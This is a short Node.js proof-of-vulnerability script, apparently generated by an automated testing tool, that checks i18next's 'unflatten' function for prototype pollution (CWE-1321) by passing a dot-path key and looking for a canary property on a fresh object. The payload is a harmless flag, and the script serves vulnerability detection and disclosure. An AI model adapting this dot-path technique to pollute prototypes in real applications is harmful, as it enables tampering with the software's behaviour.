// Deterministic PoV (PBT backend) for CWE-1321 — key='object', proto_pollution_dotpath.
// Rendered from the shrunk witness; no LLM, no random seed. Run: node pov.js
const mod = require("i18next");
const target = mod["unflatten"];
try { target("object._dt_pov_canary", {}, true); } catch (e) {}
if (({})._dt_pov_canary === true) console.log("DELTATAINT_TRIGGERED");
else console.log("no_trigger");
